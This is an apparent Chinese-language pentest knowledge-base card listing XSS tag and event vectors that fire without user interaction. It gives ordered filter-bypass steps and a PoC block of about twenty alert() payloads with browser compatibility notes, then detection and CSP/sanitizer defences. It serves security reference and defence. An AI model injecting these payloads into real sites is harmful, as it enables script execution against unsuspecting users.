---
id: web-generic-xss-auto-trigger-tag-event-vectors
title: '无过滤 XSS 自动触发标签/事件向量清单：svg onload、img onerror、details open ontoggle、autofocus onfocus、body onscroll、marquee onstart、keygen/isindex 与 link import、javascript: 伪协议'
type: scenario
domain: web
path: web/generic/xss
technique: xss-auto-trigger-tag-event-vectors
tags:
- xss
- payload
- event-handler
- autofocus
- html-tag
- javascript-uri
- filter-bypass
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-17'
updated: '2026-12-17'
verification:
  verified_by: V1360
  verified_at: '2026-12-17T13:02:44+08:00'
  notes: '已对照原文『无任何过滤情况下 一些常见标签』逐项核对：<script>/<img onerror>/<input autofocus onfocus>/onblur 抢焦点/<details open ontoggle>/<svg onload>/<select>/<iframe onload>/<video source onerror>/<audio onerror>/<body onload>/<body onscroll+autofocus>/<textarea>/<keygen 仅火狐>/<marquee Chrome 不行>/<isindex 仅 IE>/<link rel=import 无 CSP>/javascript: 伪协议 a-iframe-img-form/expression/table background 及浏览器标注均与原文一致。复核同场景：top 候选 web-generic-xss-scriptless-execution-vectors（cosine 0.935）为『只过滤 script 标签』场景且只列常见载体，本卡为自动触发向量全清单并含 body onscroll/marquee/keygen/isindex/link import/expression/background 与兼容性说明，dedup 判 related 而非重复，保留；无 URL/来源。'
url: /docs/web/generic/xss/web-generic-xss-auto-trigger-tag-event-vectors/
draft: false
kb_aliases:
- XSS 自动触发标签清单
- 无交互 XSS payload 清单
- autofocus onfocus XSS 向量
- details ontoggle XSS
- onscroll autofocus XSS
- marquee onstart XSS
- link rel=import XSS
- javascript 伪协议标签
---

## 一句话结论

无过滤（或只做弱过滤）的 HTML 注入点，除 `<script>alert(1)</script>` 外还有大量无需用户交互即可自动触发 JS 的标签/事件组合：`<img src=1 onerror=...>`、`<svg onload=...>`、`<iframe onload=...>`、`<video><source onerror=...>`、`<audio src=x onerror=...>`、`<input/select/textarea onfocus autofocus>`、`<body onload>`、`<body onscroll>`+`autofocus`、`<details open ontoggle>`、`<marquee onstart>`、`<keygen autofocus onfocus>`、`<isindex type=image src=1 onerror>`，以及 `javascript:` 伪协议（a/iframe/form/img）、`link rel=import` 外链 JS 与 IE 的 expression/background。

## 原理

- HTML 事件处理器属性（`on*`）里的字符串在事件触发时作为 JS 执行；不同标签的自动触发条件不同：
  - `img` / `audio` / `video > source`：资源加载失败触发 `onerror`（自动）；
  - `svg` / `iframe` / `body`：加载完成触发 `onload`（自动）；
  - `input` / `select` / `textarea`：`autofocus` 让元素在页面加载后自动获得焦点并触发 `onfocus`（无需交互；`input onblur` 可与 `<input autofocus>` 抢焦点互补触发）；
  - `details`：`open` 属性让元素默认展开并触发 `ontoggle`（自动）；
  - `body onscroll` + 底部 `<input autofocus>`：autofocus 会把页面滚动到输入框，触发 `onscroll`（自动）；
  - `marquee onstart` 在跑马灯开始滚动时触发（原文注明 Chrome 不行，Firefox/IE 可用）；`keygen autofocus onfocus` 仅 Firefox；`isindex type=image src=1 onerror` 仅 IE；
  - `a href`、`iframe src`、`form action` 的 `javascript:` 伪协议在导航/加载时执行；`img src=javascript:` 仅 IE7 以下；
  - `<link rel=import href=...>` 可在无 CSP 时加载远程 HTML imports 里的 JS；
  - IE7- 的 CSS `expression()` 与 `table background=javascript:`（Opera 10.5 / IE6）为老浏览器向量。
- 原文测试浏览器为 Firefox、Chrome、IE11（部分向量按浏览器标注）。

## 触发条件

- 输入可注入 HTML 标签/属性，且未被转义或白名单 sanitizer 清理；
- 目标浏览器与标签/事件兼容（见括号注释）；
- 页面 CSP 允许内联事件处理器 / `javascript:` URL / 外部 import。

## 利用步骤

1. 先试最通用的自动向量：`<script>alert(1)</script>`、`<img src=1 onerror=alert(1)>`、`<svg onload=alert(1)>`。
2. 若 `<script>`、`img` 被过滤，按可用标签轮换：`<details open ontoggle=...>` → `<input autofocus onfocus=...>` → `<select/textarea autofocus onfocus=...>` → `<video><source onerror=...>` → `<audio src=x onerror=...>` → `<iframe onload=...>` → `<body onload=...>`。
3. 无交互焦点/滚动触发用 `autofocus`（`<input onfocus=... autofocus>`，或 `<body onscroll=...>` + 底部 `<input autofocus>`）。
4. 事件属性被过滤时换 `javascript:` 伪协议：`<a href="javascript:alert(1)">x</a>`、`<iframe src=javascript:alert(1)>`、`<form action="javascript:alert(1)"><input type=submit>`；或 `<link rel=import href="http://.../1.js">`（无 CSP）；老浏览器试 `<img style="xss:expression(alert(1))">` / `<table background=javascript:alert(1)>`。
5. 结合目标浏览器与 CSP 验证是否执行。

## PoC

```html
<script>alert("xss");</script>
<img src=1 onerror=alert("xss");>
<input onfocus="alert('xss');" autofocus>
<input onblur=alert("xss") autofocus><input autofocus>
<details open ontoggle="alert('xss');">
<svg onload=alert("xss");>
<select onfocus=alert(1) autofocus>
<iframe onload=alert("xss");></iframe>
<video><source onerror="alert(1)">
<audio src=x onerror=alert("xss");>
<body/onload=alert("xss");>
<body onscroll=alert("xss");><br>...(N 个 br)...<input autofocus>
<textarea onfocus=alert("xss"); autofocus>
<keygen autofocus onfocus=alert(1)>            <!-- 仅 Firefox -->
<marquee onstart=alert("xss")></marquee>        <!-- Chrome 不行，Firefox/IE 可以 -->
<isindex type=image src=1 onerror=alert("xss")> <!-- 仅 IE -->
<link rel=import href="http://127.0.0.1/1.js">  <!-- 需无 CSP -->
<a href="javascript:alert(`xss`);">xss</a>
<iframe src=javascript:alert('xss');></iframe>
<form action="Javascript:alert(1)"><input type=submit>
<table background=javascript:alert(1)></table>  <!-- Opera 10.5 / IE6 -->
```

## 变体与关联

- 只过滤 `<script>` 时的替代载体总览：`web-generic-xss-scriptless-execution-vectors`。
- autofocus 对任意自定义标签生效（Chrome）：`web-generic-xss-custom-tag-autofocus-onfocus-auto-trigger`。
- 锚点聚焦型：`web-generic-xss-custom-tag-tabindex-anchor-onfocus-bypass`。
- CSS 动画自动触发：`web-generic-xss-css-animation-transition-auto-trigger`。
- marquee onstart 黑名单缺口案例：`web-generic-xss-guestbook-title-marquee-onstart-blacklist-gap`。

## 检测与防御

- 检测：响应/存储内容中出现 `<svg`、`on*=`、`autofocus`、`ontoggle`、`onscroll`、`onstart`、`javascript:`、`rel=import`、`expression(` 等组合。
- 防御：输出上下文编码；富文本用白名单 sanitizer（DOMPurify/HTMLPurifier）限制标签/属性/协议；部署 CSP（禁 `unsafe-inline`，限制 `script-src`）。
